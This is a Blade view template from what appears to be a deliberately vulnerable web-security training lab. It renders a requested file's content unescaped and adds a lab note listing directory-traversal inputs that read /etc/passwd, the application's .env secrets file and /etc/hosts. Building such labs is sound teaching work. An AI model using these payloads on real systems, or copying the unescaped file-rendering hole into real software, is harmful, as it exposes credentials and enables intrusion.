@extends('layouts.app')
@section('title', 'Page Viewer')

@section('content')
<div class="container py-5">
    <h1 style="font-size: 28px; font-weight: 700;">Page Viewer</h1>

    <div class="card border-0 shadow-sm mt-3" style="border-radius: 12px;">
        <div class="card-body p-4">
            <small class="text-muted">Viewing: {{ $file }}</small>
            <hr>
            <div>{!! $content !!}</div>
        </div>
    </div>

    <div class="lab-note">
        <strong>LFI / Directory Traversal:</strong> Try:
        <ul class="mb-0 mt-1">
            <li><code>/pages?file=../../../../etc/passwd</code></li>
            <li><code>/pages?file=../../../.env</code></li>
            <li><code>/pages?file=/etc/hosts</code></li>
        </ul>
    </div>
</div>
@endsection
